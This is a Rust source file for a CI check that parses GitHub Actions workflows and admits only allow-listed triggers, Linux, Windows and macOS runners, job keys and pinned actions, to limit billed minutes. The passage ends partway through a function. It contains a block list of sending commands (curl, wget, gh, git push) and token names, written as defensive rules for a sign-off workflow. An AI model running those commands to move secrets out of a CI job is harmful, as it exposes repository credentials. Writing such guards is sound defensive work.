// SPDX-License-Identifier: AGPL-3.0-or-later
//! `actions-check`: GitHub Actions runs a release on a tag, the gate on a pull request and after
//! each merge to `main`, a macOS build when a person starts one, and nothing else.
//!
//! ## Why this exists
//!
//! A workflow that ran on every push to `main`, with a macOS runner billed at ten Linux
//! minutes a minute, once made hundreds of failing runs and spent a month's Actions minutes
//! before it was switched off. The cause was two lines nobody read as a cost, and nothing read
//! `.github/workflows/` at all.
//!
//! ## An allow-list, over a real parse
//!
//! The first version of this was a line scanner that looked for the *bad* forms, and the
//! assessor planted six workflows it passed — `on: {push: {branches: [main]}}`, a quoted
//! `"runs-on":`, `runs-on : macos-latest`, a job inside a flow mapping, a reusable-workflow job
//! with no `runs-on` at all — and four triggers (`schedule`, `create`, `merge_group`,
//! `workflow_run`) it never named. A deny-list over YAML fails open twice: once for every form
//! the scanner does not read, and once for every trigger nobody thought to list.
//!
//! So each file is parsed with `yaml-rust2`, and **admitted only if every part of it is named
//! below**; anything else is refused with the file and the key. What is admitted:
//!
//! - **one YAML document**, a mapping whose keys are among [`TOP_KEYS`], with `on` and `jobs`;
//! - **`on`**: a mapping whose keys are `push` and, optionally, `workflow_dispatch`. `push` is a
//!   mapping whose **only** key is `tags`, a non-empty list of strings (or one string).
//!   `workflow_dispatch`, if present, is empty — no `inputs`, which would let a dispatch
//!   choose what runs. No other trigger, in any spelling — **except in [`LINT`], by name**,
//!   whose `on` is a mapping whose only key is `pull_request`, empty: the fast gate on every
//!   pull request, and nothing else. Any other file with `pull_request` is refused, and so is
//!   [`LINT`] with any trigger beside it or any filter on it. [`SIGNOFF`] is the second file
//!   admitted on `pull_request`, by name, on the same terms: the sign-off check every
//!   repository is born with, and it may do less than [`LINT`] (below). [`WINDOWS`] is the
//!   third, on the same terms: the workspace built and its daemon-free crate tests run on
//!   Windows, which the protocol asks of every device platform on every pull
//!   request. [`SUITE`] is the fourth, on the same terms: the whole integration suite, built
//!   once and run in shards. Beside `pull_request`, [`LINT`], [`WINDOWS`] and [`SUITE`] (the
//!   files in [`ON_MAIN`]) may carry `push` whose only key is `branches`, the list `[main]`
//!   exactly: the run after each merge that saves the build cache every pull request's first
//!   push restores. It gates nothing. No other branch, no pattern, no `tags`, `paths` or
//!   `branches-ignore`, and not in [`SIGNOFF`];
//! - **`jobs`**: a non-empty mapping; each job a mapping whose keys are among [`JOB_KEYS`],
//!   with `runs-on` **exactly one of [`RUNNERS`]** — the standard GitHub-hosted Linux labels,
//!   so no list, no label group, no self-hosted runner and no larger runner
//!   (`ubuntu-latest-64-cores` is billed many times the standard minute). `runs-on` being one
//!   label does not stop a job multiplying: `strategy` is not among [`JOB_KEYS`], so a matrix
//!   is refused as a key, not as a runner. `container`, `services`, `environment` and
//!   `continue-on-error` are not among them either, nor are `name`, `if`, `concurrency`,
//!   `outputs` and `defaults`: the list is what the release workflow uses. **No job-level
//!   `uses:`**, since a reusable workflow brings its own runners and triggers from a file this
//!   does not read, and no `<<` merge key, which would bring keys this never saw. The
//!   runners that are not Linux are [`WINDOWS_RUNNER`], in [`WINDOWS`] and in no other file,
//!   and the two of [`MAC_LEGS`], in [`MAC`] and in no other file.
//!
//! [`WINDOWS`] is held to a shape of its own ([`windows_shape`]), because a Windows minute is
//! the dearer one and the file is the one place it is admitted: **exactly one job**, on
//! [`WINDOWS_RUNNER`] and no other label, with a `timeout-minutes` of at most
//! [`WINDOWS_MAX_MINUTES`], and **every step's `uses:` pinned** to a full commit
//! (`owner/repo@<40 hex>`), so a moved tag cannot run someone else's code in it.
//!
//! [`MAC`] is held to a shape of its own ([`mac_trigger`], [`mac_shape`]), because a macOS
//! minute is billed at ten Linux ones: `on` is an empty `workflow_dispatch` and nothing beside
//! it, so a person starts it each time; **exactly one job**, over the matrix that is
//! [`MAC_LEGS`] exactly, `fail-fast: false`, with `runs-on` [`MAC_RUNS_ON`] and a
//! `timeout-minutes` of at most [`MAC_MAX_MINUTES`]; and the token is `contents: read`.
//!
//! [`SUITE`] is held to a shape of its own ([`suite_shape`]), because its matrix is the one
//! that runs on every pull request: `strategy` is a job key there and in [`MAC`], and a
//! job-level `if` there and nowhere else, the matrix is `fail-fast: false` and one literal list `shard: [0, 1, …]` of at most
//! [`SUITE_MAX_SHARDS`] (no `include`, nothing computed), the `if` is [`SUITE_IF`] alone, every
//! job has a `timeout-minutes` of at most [`SUITE_MAX_MINUTES`], the token is `contents: read`
//! and no job is granted more, and every checkout is the pull request's own head and keeps no
//! credentials.
//!
//! **The gate's actions are named, each at its commit** ([`gate_actions`]): in [`LINT`] and
//! [`WINDOWS`] a step may use the checkout and the cache's restore and save and nothing else,
//! and [`SUITE`] may also use the artifact upload and download that hand its build to its
//! shards. [`MAC`] is held the same way, to the checkout and the artifact upload. A step naming another action, or one of these at another commit, is refused; moving
//! one is a change to this list, reviewed with the header that resolves it.
//!
//! What the steps do is not this check's business: it holds *when* a workflow runs and *on
//! what*, which is what spends the budget. [`SIGNOFF`] is the one exception, because it runs
//! on every pull request, a fork's among them, and is admitted to read that pull request's
//! commits. What is held of it, and only this:
//!
//! - **its shape**: top-level keys `name`, `on` and `jobs` alone; one job, whose keys are
//!   `runs-on` and `steps`; exactly two steps, `actions/checkout` pinned to a full commit and
//!   then one `run`, each with at most a `name`;
//! - **the checkout keeps no credentials**: its `with` carries `persist-credentials: false`,
//!   and besides it at most `fetch-depth`;
//! - **what reaches the step from the event**: every `${{ … }}` expression anywhere in the
//!   file is `github.event.pull_request.base.sha` or `github.event.pull_request.head.sha`,
//!   two commit ids, and nothing a pull request's author writes (its title, its branch's name,
//!   an input) is interpolated into the script;
//! - **what the step names**: its `run` text names none of `curl`, `wget`, `gh` or
//!   `git push`, as words, and the file names no `secrets`, `github.token` or `GITHUB_TOKEN`.
//!
//! What it does not hold: what the script computes from the commits, or a sending command it
//! does not name (a shell's own `/dev/tcp`, an interpreter). Those are read by the reviewer of
//! a change to the file; this keeps the plain ways out of it, and keeps the file from growing
//! into a second gate with its own reach.
//!
//! Enforcing: it is green on the tree it lands on, so it blocks nobody, and the failure it
//! closes cost a month's budget.

use std::path::Path;

use yaml_rust2::{Yaml, YamlLoader};

/// Where GitHub reads workflows from. Only the top level; GitHub reads nothing below it.
const DIR: &str = ".github/workflows";

/// The one workflow admitted on `pull_request`, by file name: `just lint` on every pull
/// request. Named rather than recognised by what it runs, because what its steps do is not
/// this check's business and a name cannot drift into a second one.
const LINT: &str = "lint.yml";

/// The second workflow admitted on `pull_request`, by file name: every commit a pull request
/// brings is signed off by its author and none is made as an agent. Every repository takes it
/// at its first commit; its steps are held to [`signoff_shape`].
const SIGNOFF: &str = "signoff.yml";

/// The third workflow admitted on `pull_request`, by file name: the workspace built and the
/// daemon-free crate tests run on Windows. The one file a Windows runner is admitted
/// in; its shape is held by [`windows_shape`].
const WINDOWS: &str = "windows.yml";

/// The fourth workflow admitted on `pull_request`, by file name: the whole integration suite,
/// built once and run in shards. Its shape, its matrix among it, is held by [`suite_shape`].
const SUITE: &str = "suite.yml";

/// The one workflow admitted on `workflow_dispatch` alone, by file name: the headless binaries
/// built for macOS when a person asks. The one file a macOS runner is admitted in; its trigger
/// is held by [`mac_trigger`] and its shape by [`mac_shape`].
const MAC: &str = "mac-build.yml";

/// [`MAC`]'s matrix, exactly: each architecture and the standard GitHub-hosted runner it is
/// built on. No larger runner, and no third leg.
const MAC_LEGS: &[(&str, &str)] = &[("aarch64", "macos-15"), ("x86_64", "macos-15-intel")];

/// The one `runs-on` [`MAC`]'s job may carry: its matrix's own runner, which [`MAC_LEGS`] is.
const MAC_RUNS_ON: &str = "${{ matrix.runner }}";

/// The ceiling on [`MAC`]'s `timeout-minutes`, as [`WINDOWS_MAX_MINUTES`] is.
const MAC_MAX_MINUTES: i64 = 120;

/// The gate's files that also run after each merge to `main`, on `push` to it alone
/// ([`push_is_main_only`]): their caches, saved there, are the ones every pull request's first
/// push restores. [`SIGNOFF`] saves nothing and reads a pull request's commits, so it is not here.
const ON_MAIN: &[&str] = &[LINT, WINDOWS, SUITE];

/// The most shards [`SUITE`]'s matrix may list: each is a billed runner, and the matrix is
/// held to a literal list so the number is read here, not computed on the day.
const SUITE_MAX_SHARDS: usize = 8;

/// The ceiling on every [`SUITE`] job's `timeout-minutes`: the whole is to finish well under
/// an hour, and a hung case stops there.
const SUITE_MAX_MINUTES: i64 = 60;

/// The one job-level `if` [`SUITE`] may carry: run after a red, so the check a pull request
/// reads is red rather than skipped, and not after a cancel.
const SUITE_IF: &str = "${{ !cancelled() }}";

/// The actions the pull-request gate may use, each at the one commit its header resolves.
const GATE_CHECKOUT: &str = "actions/checkout@11d5960a326750d5838078e36cf38b85af677262";
const GATE_CACHE_RESTORE: &str = "actions/cache/restore@55cc8345863c7cc4c66a329aec7e433d2d1c52a9";
const GATE_CACHE_SAVE: &str = "actions/cache/save@55cc8345863c7cc4c66a329aec7e433d2d1c52a9";
const GATE_UPLOAD: &str = "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9";
const GATE_DOWNLOAD: &str = "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333";

/// Every action `file` may name in a step, if it is one of the gate's files or [`MAC`]: [`LINT`] and
/// [`WINDOWS`] check out and keep what they compiled; [`SUITE`] also hands its binaries from
/// the build to the shards; [`MAC`] checks out and uploads what it built. `None` for a file this list does not hold.
fn gate_actions(file: &str) -> Option<&'static [&'static str]> {
    match file {
        LINT | WINDOWS => Some(&[GATE_CHECKOUT, GATE_CACHE_RESTORE, GATE_CACHE_SAVE]),
        SUITE => Some(&[GATE_CHECKOUT, GATE_CACHE_RESTORE, GATE_CACHE_SAVE, GATE_UPLOAD, GATE_DOWNLOAD]),
        MAC => Some(&[GATE_CHECKOUT, GATE_UPLOAD]),
        _ => None,
    }
}

/// The runner [`WINDOWS`]'s one job runs on, and the only label it may name: the standard
/// GitHub-hosted Windows x86_64 runner. No larger runner, and no arm64 one (not built, not
/// promised).
const WINDOWS_RUNNER: &str = "windows-latest";

/// The ceiling on [`WINDOWS`]'s `timeout-minutes`: a hung step stops there, not at the
/// platform's six hours.
const WINDOWS_MAX_MINUTES: i64 = 120;

/// The one action [`SIGNOFF`] may use, pinned to a full commit.
const CHECKOUT: &str = "actions/checkout@";

/// The only `${{ … }}` expressions [`SIGNOFF`] may hold: the two commit ids its range is.
const SIGNOFF_EXPRESSIONS: &[&str] = &[
    "github.event.pull_request.base.sha",
    "github.event.pull_request.head.sha",
];

/// Commands [`SIGNOFF`]'s step may not name: it reads commits, and sends nothing.
const SIGNOFF_SENDERS: &[&str] = &["curl", "wget", "gh"];

/// Every `${{ … }}` expression in `text`, trimmed, or `Err` at one left open.
fn expressions(text: &str) -> Result<Vec<String>, String> {
    let mut out = Vec::new();
    let mut rest = text;
    while let Some(i) = rest.find("${{") {
        let after = &rest[i + 3..];
        let Some(j) = after.find("}}") else {
            return Err("an `${{` with no `}}` after it".into());
        };
        out.push(after[..j].trim().to_string());
        rest = &after[j + 2..];
    }
    Ok(out)
}

/// The words of a shell text: runs of letters, digits and `_ . -`, so `$(curl` and `;curl`
/// are the word `curl` and `github.event` is not `gh`.
fn words(text: &str) -> Vec<&str> {
    text.split(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '-')))
        .filter(|w| !w.is_empty())
        .collect()
}

/// Top-level keys a workflow may carry. Anything else — including a YAML merge key `<<`,
/// which the parser leaves unresolved — is refused rather than guessed at.
const TOP_KEYS: &[&str] = &[
    "name",
    "run-name",
    "on",
    "permissions",
    "env",
    "defaults",
    "concurrency",
    "jobs",
];

/// Job-level keys a job may carry: exactly the ones `.github/workflows/release.yml` uses, and no
/// more. A future workflow that needs another adds it here with its reason. `uses` (a reusable
/// workflow) and `<<` (a merge key the parser leaves unresolved) are absent on purpose. So are
/// `strategy` (a matrix multiplies a job into as many billed ones as it lists), `container`,
/// `services`, `environment`, `continue-on-error`, and `name`, `if`, `concurrency`, `outputs`
/// and `defaults` (`defaults.run` changes the shell and directory of every step).
const JOB_KEYS: &[&str] = &[
    "needs",
    "runs-on",
    "permissions",
    "env",
    "steps",
    "timeout-minutes",
];

/// The runner labels admitted: the standard GitHub-hosted Linux runners, and no larger one.
const RUNNERS: &[&str] = &["ubuntu-latest", "ubuntu-24.04", "ubuntu-22.04"];

fn key(k: &Yaml) -> String {
    match k {
        Yaml::String(s) => s.clone(),
        other => format!("{other:?}"),
    }
}

/// Every refusal for one workflow file, named `file`, each naming the key it is about.
pub(crate) fn refusals(file: &str, text: &str) -> Vec<String> {
    let docs = match YamlLoader::load_from_str(text) {
        Ok(d) => d,
        Err(e) => return vec![format!("not YAML this can read: {e}")],
    };
    let [doc] = docs.as_slice() else {
        return vec![format!(
            "{} YAML documents; a workflow is exactly one",
            docs.len()
        )];
    };
    let Yaml::Hash(top) = doc else {
        return vec!["the document is not a mapping".into()];
    };
    let mut out = Vec::new();
    for k in top.keys() {
        let k = key(k);
        if !TOP_KEYS.contains(&k.as_str()) {
            out.push(format!(
                "top-level key `{k}` is not one this admits ({})",
                TOP_KEYS.join(", ")
            ));
        }
    }
    match top.get(&Yaml::String("on".into())) {
        None => out.push("no `on:` — a workflow here runs on a pushed tag, and says so".into()),
        Some(on) if file == LINT || file == SIGNOFF || file == WINDOWS || file == SUITE => {
            pull_request_trigger(&mut out, file, on)
        }
        Some(on) if file == MAC => mac_trigger(&mut out, on),
        Some(on) => triggers(&mut out, on),
    }
    match top.get(&Yaml::String("jobs".into())) {
        None => out.push("no `jobs:`".into()),
        Some(jobs) => check_jobs(&mut out, file, jobs),
    }
    if file == SIGNOFF {
        signoff_shape(&mut out, top, text);
    }
    if file == WINDOWS {
        windows_shape(&mut out, top);
    }
    if file == SUITE {
        suite_shape(&mut out, top);
    }
    if file == MAC {
        mac_shape(&mut out, top);
    }
    if let Some(allowed) = gate_actions(file) {
        gate_uses(&mut out, file, top, allowed);
    }
    out
}

/// Every step's `uses:` in `file` is one of `allowed`, exactly: the action and the commit.
fn gate_uses(out: &mut Vec<String>, file: &str, top: &yaml_rust2::yaml::Hash, allowed: &[&str]) {
    let Some(Yaml::Hash(jobs)) = top.get(&Yaml::String("jobs".into())) else {
        return;
    };
    for (name, job) in jobs {
        let name = key(name);
        let Yaml::Hash(job) = job else { continue };
        let Some(Yaml::Array(steps)) = job.get(&Yaml::String("steps".into())) else {
            continue;
        };
        for (i, step) in steps.iter().enumerate() {
            let Yaml::Hash(step) = step else { continue };
            match step.get(&Yaml::String("uses".into())) {
                None => {}
                Some(Yaml::String(u)) if allowed.contains(&u.as_str()) => {}
                Some(other) => out.push(format!(
                    "`jobs.{name}.steps[{i}].uses` in {file} is {} — the actions here are {} and no other",
                    shape(other),
                    allowed.join(", ")
                )),
            }
        }
    }
}

/// A `permissions` mapping that grants `contents: read` and nothing else, or nothing at all.
fn read_only(permissions: &Yaml) -> bool {
    match permissions {
        Yaml::Hash(h) => h.iter().all(|(k, v)| key(k) == "contents" && matches!(v, Yaml::String(s) if s == "read")),
        _ => false,
    }
}

/// [`MAC`]'s trigger: an empty `workflow_dispatch`, and nothing beside it.
fn mac_trigger(out: &mut Vec<String>, on: &Yaml) {
    let by_hand = match on {
        Yaml::Hash(on) => {
            on.len() == 1
                && match on.get(&Yaml::String("workflow_dispatch".into())) {
                    Some(Yaml::Null) => true,
                    Some(Yaml::Hash(h)) => h.is_empty(),
                    _ => false,
                }
        }
        _ => false,
    };
    if !by_hand {
        out.push(format!(
            "`on` in {MAC} is not an empty `workflow_dispatch:` alone — a person starts it, and no push, tag or pull request does"
        ));
    }
}

/// What [`MAC`] may be: one job, over [`MAC_LEGS`] exactly, on the matrix's own runner, bounded
/// in minutes, its token read-only.
fn mac_shape(out: &mut Vec<String>, top: &yaml_rust2::yaml::Hash) {
    match top.get(&Yaml::String("permissions".into())) {
        Some(p @ Yaml::Hash(h)) if !h.is_empty() && read_only(p) => {}
        _ => out.push(format!("`permissions` in {MAC} is not `contents: read` — a build reads the tree and writes nothing")),
    }
    let Some(Yaml::Hash(jobs)) = top.get(&Yaml::String("jobs".into())) else {
        return;
    };
    if jobs.len() != 1 {
        out.push(format!("{MAC} has {} jobs — it has one, over its two runners", jobs.len()));
    }
    for (name, job) in jobs {
        let name = key(name);
        let Yaml::Hash(job) = job else { continue };
        if !matches!(job.get(&Yaml::String("runs-on".into())), Some(Yaml::String(l)) if l == MAC_RUNS_ON) {
            out.push(format!("`jobs.{name}.runs-on` in {MAC} is not `{MAC_RUNS_ON}` — it runs on its matrix's two runners"));
        }
        if !matches!(job.get(&Yaml::String("timeout-minutes".into())), Some(Yaml::Integer(m)) if (1..=MAC_MAX_MINUTES).contains(m)) {
            out.push(format!(
                "`jobs.{name}.timeout-minutes` in {MAC} is not a whole number of minutes from 1 to {MAC_MAX_MINUTES}"
            ));
        }
        if job.get(&Yaml::String("permissions".into())).is_some_and(|p| !read_only(p)) {
            out.push(format!("`jobs.{name}.permissions` in {MAC} grants more than `contents: read`"));
        }
        if !job.get(&Yaml::String("strategy".into())).is_some_and(mac_matrix) {
            out.push(format!(
                "`jobs.{name}.strategy` in {MAC} is not `fail-fast: false` over `matrix.include` of {} and nothing else",
                MAC_LEGS.iter().map(|(a, r)| format!("{a} on `{r}`")).collect::<Vec<_>>().join(", ")
            ));
        }
    }
}

/// Whether `strategy` is [`MAC`]'s: `{fail-fast: false, matrix: {include: [{arch, runner}, …]}}`,
/// the entries [`MAC_LEGS`] in order, and no other key at any level.
fn mac_matrix(strategy: &Yaml) -> bool {
    let leg = |(arch, runner): &(&str, &str)| {
        let mut h = yaml_rust2::yaml::Hash::new();
        h.insert(Yaml::String("arch".into()), Yaml::String((*arch).into()));
        h.insert(Yaml::String("runner".into()), Yaml::String((*runner).into()));
        h
    };
    let Yaml::Hash(strategy) = strategy else { return false };
    let Some(Yaml::Hash(matrix)) = strategy.get(&Yaml::String("matrix".into())) else {
        return false;
    };
    let Some(Yaml::Array(include)) = matrix.get(&Yaml::String("include".into())) else {
        return false;
    };
    strategy.len() == 2
        && matches!(strategy.get(&Yaml::String("fail-fast".into())), Some(Yaml::Boolean(false)))
        && matrix.len() == 1
        && include.len() == MAC_LEGS.len()
        && include.iter().zip(MAC_LEGS).all(|(got, want)| {
            let want = leg(want);
            matches!(got, Yaml::Hash(got) if got.len() == want.len() && want.iter().all(|(k, v)| got.get(k) == Some(v)))
        })
}

/// What [`SUITE`] may be beyond the gate's actions: every job bounded at
/// [`SUITE_MAX_MINUTES`]; a matrix only as `strategy: {fail-fast: false, matrix: {shard: [0, 1,
/// …, n-1]}}` with `n` at most [`SUITE_MAX_SHARDS`]; a job-level `if` only as [`SUITE_IF`]; the
/// token read-only (`contents: read` at the top, and no job granted more); and every checkout
/// of the pull request's own head, keeping no credentials.
fn suite_shape(out: &mut Vec<String>, top: &yaml_rust2::yaml::Hash) {
    match top.get(&Yaml::String("permissions".into())) {
        Some(p @ Yaml::Hash(h)) if !h.is_empty() && read_only(p) => {}
        _ => out.push(format!("`permissions` in {SUITE} is not `contents: read` — the gate's token reads and writes nothing")),
    }
    let Some(Yaml::Hash(jobs)) = top.get(&Yaml::String("jobs".into())) else {
        return;
    };
    for (name, job) in jobs {
        let name = key(name);
        let Yaml::Hash(job) = job else { continue };
        match job.get(&Yaml::String("timeout-minutes".into())) {
            Some(Yaml::Integer(m)) if (1..=SUITE_MAX_MINUTES).contains(m) => {}
            Some(other) => out.push(format!(
                "`jobs.{name}.timeout-minutes` in {SUITE} is {} — it is a whole number of minutes from 1 to {SUITE_MAX_MINUTES}",
                shape(other)
            )),
            None => out.push(format!(
                "`jobs.{name}` in {SUITE} has no `timeout-minutes` — every job says when it stops, at most {SUITE_MAX_MINUTES}"
            )),
        }
        if let Some(p) = job.get(&Yaml::String("permissions".into())) {
            if !read_only(p) {
                out.push(format!("`jobs.{name}.permissions` in {SUITE} grants more than `contents: read`"));
            }
        }
        match job.get(&Yaml::String("if".into())) {
            None => {}
            Some(Yaml::String(c)) if c == SUITE_IF => {}
            Some(other) => out.push(format!(
                "`jobs.{name}.if` in {SUITE} is {} — a job runs on every pull request, or after a red as `{SUITE_IF}`",
                shape(other)
            )),
        }
        if let Some(strategy) = job.get(&Yaml::String("strategy".into())) {
            if let Err(why) = shard_matrix(strategy) {
                out.push(format!("`jobs.{name}.strategy` in {SUITE} {why}"));
            }
        }
        let Some(Yaml::Array(steps)) = job.get(&Yaml::String("steps".into())) else {
            continue;
        };
        for (i, step) in steps.iter().enumerate() {
            let Yaml::Hash(step) = step else { continue };
            if !matches!(step.get(&Yaml::String("uses".into())), Some(Yaml::String(u)) if u.starts_with(CHECKOUT)) {
                continue;
            }
            let with = match step.get(&Yaml::String("with".into())) {
                Some(Yaml::Hash(w)) => Some(w),
                _ => None,
            };
            let keeps_none = with.is_some_and(|w| {
                matches!(w.get(&Yaml::String("persist-credentials".into())), Some(Yaml::Boolean(false)))
            });
            if !keeps_none {
                out.push(format!(
                    "`jobs.{name}.steps[{i}].with.persist-credentials` in {SUITE} is not `false` — the checkout keeps no credentials"
                ));
            }
            let head = with.is_some_and(|w| {
                matches!(w.get(&Yaml::String("ref".into())), Some(Yaml::String(r)) if r == "${{ github.event.pull_request.head.sha }}")
            });
            if !head {
                out.push(format!(
                    "`jobs.{name}.steps[{i}].with.ref` in {SUITE} is not the pull request's own head (`${{{{ github.event.pull_request.head.sha }}}}`)"
                ));
            }
        }
    }
}

/// [`SUITE`]'s one matrix: `fail-fast: false` and `matrix.shard` the literal list `0..n`,
/// `1 <= n <=` [`SUITE_MAX_SHARDS`], and no other key at either level (no `include`, which
/// adds jobs the list does not show, and no `max-parallel`).
fn shard_matrix(strategy: &Yaml) -> Result<(), String> {
    let Yaml::Hash(strategy) = strategy else {
        return Err(format!("is {} — it is a mapping of `fail-fast` and `matrix`", shape(strategy)));
    };
    for k in strategy.keys() {
        let k = key(k);
        if !["fail-fast", "matrix"].contains(&k.as_str()) {
            return Err(format!("carries `{k}` — it carries `fail-fast` and `matrix` and nothing else"));
        }
    }
    if !matches!(strategy.get(&Yaml::String("fail-fast".into())), Some(Yaml::Boolean(false))) {
        return Err("has no `fail-fast: false` — one red shard does not cancel the others, so every red is named".into());
    }
    let Some(Yaml::Hash(matrix)) = strategy.get(&Yaml::String("matrix".into())) else {
        return Err("has no `matrix` mapping".into());
    };
    if matrix.len() != 1 {
        return Err(format!("has a matrix of {} keys — it has one, `shard`", matrix.len()));
    }
    let Some(Yaml::Array(shards)) = matrix.get(&Yaml::String("shard".into())) else {
        return Err("has no `matrix.shard` list — the matrix is the shards, listed".into());
    };
    let counted = shards.iter().enumerate().all(|(i, s)| matches!(s, Yaml::Integer(n) if *n == i as i64));
    if shards.is_empty() || shards.len() > SUITE_MAX_SHARDS || !counted {
        return Err(format!(
            "has `matrix.shard` of {} entries that are not 0, 1, … in order — it lists 0 to n-1, n from 1 to {SUITE_MAX_SHARDS}",
            shards.len()
        ));
    }
    Ok(())
}

/// A `uses:` pinned to a full commit: `owner/repo@` (or `owner/repo/path@`) and forty hex
/// digits, nothing after. Not a local action (`./…`, whatever the checkout holds) and not a
/// `docker://` image, which names no commit.
fn pinned(uses: &str) -> bool {
    uses.split_once('@').is_some_and(|(action, sha)| {
        action.contains('/')
            && !action.starts_with("./")
            && !action.contains(':')
            && sha.len() == 40
            && sha.bytes().all(|b| b.is_ascii_hexdigit())
    })
}

/// What [`WINDOWS`] may be: one job on [`WINDOWS_RUNNER`], bounded in minutes, every action
/// pinned. Its runner is admitted by [`check_jobs`]; this holds that it is the only job, that
/// it runs on Windows, and that it says when it stops.
fn windows_shape(out: &mut Vec<String>, top: &yaml_rust2::yaml::Hash) {
    let Some(Yaml::Hash(jobs)) = top.get(&Yaml::String("jobs".into())) else {
        return;
    };
    if jobs.len() != 1 {
        out.push(format!(
            "{WINDOWS} has {} jobs — it has one, on `{WINDOWS_RUNNER}`",
            jobs.len()
        ));
    }
    for (name, job) in jobs {
        let name = key(name);
        let Yaml::Hash(job) = job else { continue };
        match job.get(&Yaml::String("runs-on".into())) {
            Some(Yaml::String(l)) if l == WINDOWS_RUNNER => {}
            _ => out.push(format!(
                "`jobs.{name}.runs-on` in {WINDOWS} is not `{WINDOWS_RUNNER}` — the file is the Windows build, and runs there"
            )),
        }
        match job.get(&Yaml::String("timeout-minutes".into())) {
            Some(Yaml::Integer(m)) if (1..=WINDOWS_MAX_MINUTES).contains(m) => {}
            Some(other) => out.push(format!(
                "`jobs.{name}.timeout-minutes` in {WINDOWS} is {} — it is a whole number of minutes from 1 to {WINDOWS_MAX_MINUTES}",
                shape(other)
            )),
            None => out.push(format!(
                "`jobs.{name}` in {WINDOWS} has no `timeout-minutes` — a Windows job says when it stops, at most {WINDOWS_MAX_MINUTES}"
            )),
        }
        let Some(Yaml::Array(steps)) = job.get(&Yaml::String("steps".into())) else {
            out.push(format!("`jobs.{name}.steps` in {WINDOWS} is not a list of steps"));
            continue;
        };
        for (i, step) in steps.iter().enumerate() {
            let Yaml::Hash(step) = step else { continue };
            match step.get(&Yaml::String("uses".into())) {
                None => {}
                Some(Yaml::String(u)) if pinned(u) => {}
                Some(other) => out.push(format!(
                    "`jobs.{name}.steps[{i}].uses` in {WINDOWS} is {} — every action here is `owner/repo@<a full commit>`",
                    shape(other)
                )),
            }
        }
    }
}

/// What [`SIGNOFF`] may do: read the pull request's commits, and nothing else.
fn signoff_shape(out: &mut Vec<String>, top: &yaml_rust2::yaml::Hash, text: &str) {
    for k in top.keys() {
        let k = key(k);
        if !["name", "on", "jobs"].contains(&k.as_str()) {
            out.push(format!("`{k}` in {SIGNOFF} — it carries `name`, `on` and `jobs` and nothing else"));
        }
    }
    for word in ["secrets", "github.token", "GITHUB_TOKEN"] {
        if text.contains(word) {
            out.push(format!("{SIGNOFF} names `{word}` — it reads commits and is handed no secret"));
        }
    }
    match expressions(text) {
        Err(why) => out.push(format!("{SIGNOFF} holds {why}")),
        Ok(found) => {
            for e in found {
                if !SIGNOFF_EXPRESSIONS.contains(&e.as_str()) {
                    out.push(format!(
                        "{SIGNOFF} interpolates `${{{{ {e} }}}}` — only {} reach its script, so nothing a pull request's author writes is run as code",
                        SIGNOFF_EXPRESSIONS.join(" and ")
                    ));
                }
            }
        }
    }
    let Some(Yaml::Hash(jobs)) = top.get(&Yaml::String("jobs".into())) else {
        return;
    };
    if jobs.len() != 1 {
        out.push(format!("{SIGNOFF} has {} jobs — it has one", jobs.len()));
    }
    for (name, job) in jobs {
        let name = key(name);
        let Yaml::Hash(job) = job else { continue };
        for k in job.keys() {
            let k = key(k);
            if !["runs-on", "steps"].contains(&k.as_str()) {
                out.push(format!("`jobs.{name}.{k}` in {SIGNOFF} — its job carries `runs-on` and `steps` and nothing else"));
            }
        }
        let steps = match job.get(&Yaml::String("steps".into())) {
            Some(Yaml::Array(steps)) => steps,
            _ => {
                out.push(format!("`jobs.{name}.steps` in {SIGNOFF} is not a list of steps"));
                continue;
            }
        };
        if steps.len() != 2 {
            out.push(format!(
                "`jobs.{name}.steps` in {SIGNOFF} has {} steps — it has two: the checkout, then one `run`",
                steps.len()
            ));
        }
        for (i, step) in steps.iter().enumerate() {
            let Yaml::Hash(step) = step else {
                out.push(format!("`jobs.{name}.steps[{i}]` in {SIGNOFF} is not a step"));
                continue;
            };
            let allowed: &[&str] = if i == 0 { &["name", "uses", "with"] } else { &["name", "run"] };
            for k in step.keys() {
                let k = key(k);
                if !allowed.contains(&k.as_str()) {
                    out.push(format!(
                        "`jobs.{name}.steps[{i}].{k}` in {SIGNOFF} — step {i} carries {} and nothing else",
                        allowed.join(", ")
                    ));
                }
            }
            if i == 0 {
                let pinned = match step.get(&Yaml::String("uses".into())) {
                    Some(Yaml::String(u)) => u
                        .strip_prefix(CHECKOUT)
                        .is_some_and(|sha| sha.len() == 40 && sha.bytes().all(|b| b.is_ascii_hexdigit())),
                    _ => false,
                };
                if !pinned {
                    out.push(format!(
                        "`jobs.{name}.steps[0].uses` in {SIGNOFF} is not `{CHECKOUT}<a full commit>` — the first step is the checkout, pinned"
                    ));
                }
                let with = match step.get(&Yaml::String("with".into())) {
                    Some(Yaml::Hash(with)) => Some(with),
                    _ => None,
                };
                let keeps_none = with.is_some_and(|w| {
                    matches!(w.get(&Yaml::String("persist-credentials".into())), Some(Yaml::Boolean(false)))
                });
                if !keeps_none {
                    out.push(format!(
                        "`jobs.{name}.steps[0].with.persist-credentials` in {SIGNOFF} is not `false` — the checkout keeps no credentials for the step after it"
                    ));
                }
                if let Some(with) = with {
                    for k in with.keys() {
                        let k = key(k);
                        if !["fetch-depth", "persist-credentials"].contains(&k.as_str()) {
                            out.push(format!(
                                "`jobs.{name}.steps[0].with.{k}` in {SIGNOFF} — the checkout takes `fetch-depth` and `persist-credentials` and nothing else"
                            ));
                        }
                    }
                }
            } else if let Some(Yaml::String(run)) = step.get(&Yaml::String("run".into())) {
                let w = words(run);
                for sender in SIGNOFF_SENDERS {
                    if w.contains(sender) {
                        out.push(format!(
                            "`jobs.{name}.steps[{i}].run` in {SIGNOFF} names `{sender}` — the step reads commits and sends nothing"
                        ));
                    }
                }
                if w.windows(2).any(|p| p == ["git", "push"]) {
                    out.push(format!(
                        "`jobs.{name}.steps[{i}].run` in {SIGNOFF} names `git push` — the step reads commits and sends nothing"
                    ));
                }
            } else {
                out.push(format!("`jobs.{name}.steps[{i}]` in {SIGNOFF} has no `run` — after the checkout it runs one shell step"));
            }
        }
    }
}

fn triggers(out: &mut Vec<String>, on: &Yaml) {
    let Yaml::Hash(on) = on else {
        out.push(format!(
            "`on` is {} — it must be a mapping of `push:` with `tags:` (and at most an empty `workflow_dispatch:`)",
            shape(on)
        ));
        return;
    };
